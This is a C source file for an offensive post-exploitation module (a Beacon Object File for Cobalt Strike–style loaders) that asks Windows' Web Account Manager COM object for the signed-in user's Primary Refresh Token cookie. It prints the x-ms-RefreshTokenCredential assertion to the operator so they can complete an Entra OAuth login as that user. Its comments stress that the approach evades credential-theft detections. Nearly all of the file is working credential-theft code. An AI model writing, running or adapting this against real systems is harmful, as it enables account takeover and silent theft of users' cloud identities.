/* aadprt.c — ask the local Web Account Manager for a Primary Refresh Token
 * cookie, on behalf of whoever is logged in.
 *
 * ADAPTED FROM KingOfTheNOPs/aad_prt_bof, which in turn builds on Dirk-jan
 * Mollema's ROADtoken and Lee Christensen's RequestAADRefreshToken. The
 * technique is theirs; what is reimplemented here is the plumbing, because the
 * original is a Cobalt Strike BOF against CS-Situational-Awareness-BOF's
 * base.c and this loader has a different symbol-resolution model.
 *
 * WHAT IT ACTUALLY DOES. It does not steal a token out of memory and it does
 * not touch LSASS. It asks a COM object that Windows provides for exactly this
 * purpose — IProofOfPossessionCookieInfoManager — for the cookies it would
 * attach to a request to login.microsoftonline.com. On an Entra-joined or
 * hybrid-joined host with a signed-in user, one of those cookies is
 * x-ms-RefreshTokenCredential: a signed assertion derived from the PRT, which
 * is enough to complete an OAuth flow as that user.
 *
 * SO THE INTERESTING PROPERTY IS THE OPPOSITE OF LOUD. There is no injection,
 * no handle to a sensitive process, no memory read. It is a documented COM
 * call made by the user's own session, which is what makes it worth having and
 * also what makes it invisible to the detections that watch for credential
 * theft.
 *
 * WHAT IT CANNOT DO, AND THIS IS THE WHOLE CAVEAT:
 *
 *   - The host must be Entra-joined, hybrid-joined or Workplace-joined. On a
 *     purely on-premises domain member there is NO PRT, the COM object returns
 *     zero cookies, and that is the correct answer rather than a failure.
 *   - It runs as the CALLING user. There is no PRT for a user who is not
 *     signed in, and running as SYSTEM gets SYSTEM's (nonexistent) one.
 *   - The nonce has to come from outside: the cookie is bound to it, and
 *     obtaining one means talking to login.microsoftonline.com, which this
 *     object file deliberately does not do. `roadrecon auth --prt-init`
 *     fetches it.
 *
 * STACK DISCIPLINE. The URI is built in a fixed 512-wide-character buffer,
 * 1 KB, and the nonce is bounded to fit. A larger buffer would make the
 * compiler emit a stack probe (___chkstk_ms), and an object that references it
 * cannot be loaded by this loader at all — that was measured once already on
 * bof-src/rdpinput and is enforced here by a test.
 */

/* windows.h for the types only — HRESULT, GUID, WCHAR, DWORD. Declaring a
 * dozen Win32 typedefs by hand is how a struct layout quietly goes wrong, and
 * bof-src/potato and bof-src/wsl already include it under this toolchain. No
 * Win32 FUNCTION is used from it: every call goes through a LIB$Func import
 * the loader resolves. */
#include <windows.h>
#include "bofdefs.h"

/* ── the COM surface, declared rather than included ────────────────────────
 *
 * The original carries a 10 KB proofofpossessioncookieinfo.h generated from
 * the IDL. Only one method of one interface is used, so it is written out here:
 * a vtable this short is easier to audit than a generated header, and it keeps
 * the object to a single translation unit, which is what the loader maps.
 */

typedef struct {
    WCHAR *name;
    WCHAR *data;
    DWORD  flags;
    WCHAR *p3pHeader;
} ProofOfPossessionCookieInfo;

typedef struct IProofOfPossessionCookieInfoManager IProofOfPossessionCookieInfoManager;

typedef struct {
    /* IUnknown */
    HRESULT (__stdcall *QueryInterface)(IProofOfPossessionCookieInfoManager *, const GUID *, void **);
    ULONG   (__stdcall *AddRef)(IProofOfPossessionCookieInfoManager *);
    ULONG   (__stdcall *Release)(IProofOfPossessionCookieInfoManager *);
    /* IProofOfPossessionCookieInfoManager */
    HRESULT (__stdcall *GetCookieInfoForUri)(IProofOfPossessionCookieInfoManager *,
                                             const WCHAR *uri,
                                             DWORD *cookieCount,
                                             ProofOfPossessionCookieInfo **cookies);
} IProofOfPossessionCookieInfoManagerVtbl;

struct IProofOfPossessionCookieInfoManager {
    IProofOfPossessionCookieInfoManagerVtbl *lpVtbl;
};

/* ole32, resolved by the loader as LoadLibraryA("OLE32") + GetProcAddress. */
WINBOF_IMPORT HRESULT __stdcall OLE32$CoInitializeEx(void *, DWORD);
WINBOF_IMPORT void    __stdcall OLE32$CoUninitialize(void);
WINBOF_IMPORT HRESULT __stdcall OLE32$CoCreateInstance(const GUID *, void *, DWORD,
                                                       const GUID *, void **);
WINBOF_IMPORT HRESULT __stdcall OLE32$CLSIDFromString(const WCHAR *, GUID *);
WINBOF_IMPORT HRESULT __stdcall OLE32$IIDFromString(const WCHAR *, GUID *);
WINBOF_IMPORT void    __stdcall OLE32$CoTaskMemFree(void *);

#define CLSCTX_INPROC_SERVER 0x1
#define COINIT_MULTITHREADED 0x0
#define COINIT_APARTMENTTHREADED 0x2
#ifndef RPC_E_CHANGED_MODE
#define RPC_E_CHANGED_MODE 0x80010106L
#endif

#define URI_MAX 512 /* wide characters; 1 KB of stack, below the probe threshold */

/* wappend copies src into dst at *pos, bounded. Returns 0 when it did not fit.
 *
 * WRITTEN OUT RATHER THAN CALLING lstrcatW, because the original's
 * lstrcpynW/lstrcatW pair had an off-by-one in its length arithmetic
 * (lstrcpynW's count includes the terminator) and a BOF that overruns its own
 * buffer crashes the process it was injected into. Bounded by construction is
 * shorter than bounded by argument. */
static int wappend(WCHAR *dst, int cap, int *pos, const WCHAR *src) {
    int i = 0;
    while (src[i] != 0) {
        if (*pos + 1 >= cap) {
            return 0;
        }
        dst[*pos] = src[i];
        (*pos)++;
        i++;
    }
    dst[*pos] = 0;
    return 1;
}

static int wlen(const WCHAR *s) {
    int n = 0;
    while (s[n] != 0) {
        n++;
    }
    return n;
}

void go(char *args, int len) {
    datap parser;
    BeaconDataParse(&parser, args, len);
    char *nonceA = BeaconDataExtract(&parser, NULL);

    /* The nonce arrives as the operator typed it: ASCII. The COM call wants
     * wide characters, so it is widened here rather than requiring the caller
     * to send UTF-16 through a command line. */
    WCHAR uri[URI_MAX];
    int pos = 0;

    static const WCHAR base_plain[] = L"https://login.microsoftonline.com/";
    static const WCHAR base_nonce[] =
        L"https://login.microsoftonline.com/common/oauth2/authorize?sso_nonce=";

    if (nonceA != NULL && nonceA[0] != 0) {
        if (!wappend(uri, URI_MAX, &pos, base_nonce)) {
            BeaconPrintf(CALLBACK_ERROR, "the base URI does not fit in %d characters",
                         URI_MAX);
            return;
        }
        /* Widen the nonce in place, bounded. A nonce is base64url; anything
         * outside printable ASCII is not one, and passing it on would produce
         * a request the server rejects for reasons the operator cannot see. */
        for (int i = 0; nonceA[i] != 0; i++) {
            unsigned char c = (unsigned char)nonceA[i];
            if (c < 0x20 || c > 0x7e) {
                BeaconPrintf(CALLBACK_ERROR,
                             "the nonce contains a byte that is not printable ASCII "
                             "(0x%02x at offset %d); a sso_nonce is base64url",
                             c, i);
                return;
            }
            if (pos + 1 >= URI_MAX) {
                BeaconPrintf(CALLBACK_ERROR,
                             "the nonce is too long for a %d-character URI", URI_MAX);
                return;
            }
            uri[pos] = (WCHAR)c;
            pos++;
        }
        uri[pos] = 0;
    } else {
        /* NO NONCE IS A DIFFERENT REQUEST, not a broken one. Without one the
         * cookie that comes back is not bound to a login attempt and cannot
         * complete a flow — it is still worth seeing, because its PRESENCE
         * proves the host has a PRT at all. Saying so beats returning
         * something that looks usable and is not. */
        if (!wappend(uri, URI_MAX, &pos, base_plain)) {
            BeaconPrintf(CALLBACK_ERROR, "the base URI does not fit");
            return;
        }
        BeaconPrintf(CALLBACK_OUTPUT,
                     "no nonce given: the cookie below, if any, proves this host HAS a "
                     "PRT but cannot complete a login. Get one with "
                     "`roadrecon auth --prt-init` and pass it as the argument.");
    }

    GUID clsid;
    GUID iid;
    HRESULT hr;

    hr = OLE32$CLSIDFromString(L"{A9927F85-A304-4390-8B23-A75F1C668600}", &clsid);
    if (hr < 0) {
        BeaconPrintf(CALLBACK_ERROR, "CLSIDFromString: 0x%08x", (unsigned)hr);
        return;
    }
    hr = OLE32$IIDFromString(L"{CDAECE56-4EDF-43DF-B113-88E4556FA1BB}", &iid);
    if (hr < 0) {
        BeaconPrintf(CALLBACK_ERROR, "IIDFromString: 0x%08x", (unsigned)hr);
        return;
    }

    /* The thread may already be in an apartment the BOF did not choose, which
     * is normal inside a host process. RPC_E_CHANGED_MODE is not an error
     * here: it says "already initialised differently", so the second attempt
     * matches what is already there. */
    int weInitialised = 0;
    hr = OLE32$CoInitializeEx(NULL, COINIT_MULTITHREADED);
    if ((unsigned)hr == (unsigned)RPC_E_CHANGED_MODE) {
        hr = OLE32$CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
    }
    if (hr < 0) {
        BeaconPrintf(CALLBACK_ERROR, "CoInitializeEx: 0x%08x", (unsigned)hr);
        return;
    }
    weInitialised = 1;

    IProofOfPossessionCookieInfoManager *mgr = NULL;
    hr = OLE32$CoCreateInstance(&clsid, NULL, CLSCTX_INPROC_SERVER, &iid, (void **)&mgr);
    if (hr < 0 || mgr == NULL) {
        /* THE MOST LIKELY FAILURE, AND IT IS NOT A BUG. The class is part of
         * the Web Account Manager; on a Windows Server install that was never
         * joined to Entra it may not be registered at all. Saying which is
         * the difference between "this host has no PRT" and "this tool is
         * broken". */
        BeaconPrintf(CALLBACK_ERROR,
                     "CoCreateInstance: 0x%08x — the ProofOfPossessionCookieInfoManager "
                     "class is part of the Web Account Manager. On a host that was "
                     "never Entra- or Workplace-joined it is often not registered, "
                     "which is this error rather than an empty result.",
                     (unsigned)hr);
        if (weInitialised) {
            OLE32$CoUninitialize();
        }
        return;
    }

    DWORD count = 0;
    ProofOfPossessionCookieInfo *cookies = NULL;
    hr = mgr->lpVtbl->GetCookieInfoForUri(mgr, uri, &count, &cookies);
    if (hr < 0) {
        BeaconPrintf(CALLBACK_ERROR, "GetCookieInfoForUri: 0x%08x", (unsigned)hr);
        mgr->lpVtbl->Release(mgr);
        if (weInitialised) {
            OLE32$CoUninitialize();
        }
        return;
    }

    if (count == 0 || cookies == NULL) {
        /* A MEASURED NO. The call succeeded and there is nothing: this user,
         * on this host, has no PRT for that URI. It is the expected result on
         * an on-premises-only domain member and must not read as an error. */
        BeaconPrintf(CALLBACK_OUTPUT,
                     "the call succeeded and returned NO cookies. This user has no PRT "
                     "for that URI — the expected answer on a host that is domain-"
                     "joined but not Entra-joined, and on any session where nobody is "
                     "signed in to Entra.");
        mgr->lpVtbl->Release(mgr);
        if (weInitialised) {
            OLE32$CoUninitialize();
        }
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "%lu cookie(s) for %ls", (unsigned long)count, uri);
    for (DWORD i = 0; i < count; i++) {
        const WCHAR *n = cookies[i].name ? cookies[i].name : L"(no name)";
        const WCHAR *d = cookies[i].data ? cookies[i].data : L"(no data)";
        /* The data is the thing: x-ms-RefreshTokenCredential is the assertion
         * ROADtools wants. It is printed whole, because a truncated token is
         * worse than none — it looks usable and is not. */
        BeaconPrintf(CALLBACK_OUTPUT, "  %ls (flags 0x%x, %d chars)\n  %ls",
                     n, (unsigned)cookies[i].flags, wlen(d), d);
        OLE32$CoTaskMemFree(cookies[i].name);
        OLE32$CoTaskMemFree(cookies[i].data);
        OLE32$CoTaskMemFree(cookies[i].p3pHeader);
    }
    OLE32$CoTaskMemFree(cookies);

    mgr->lpVtbl->Release(mgr);
    if (weInitialised) {
        OLE32$CoUninitialize();
    }
}
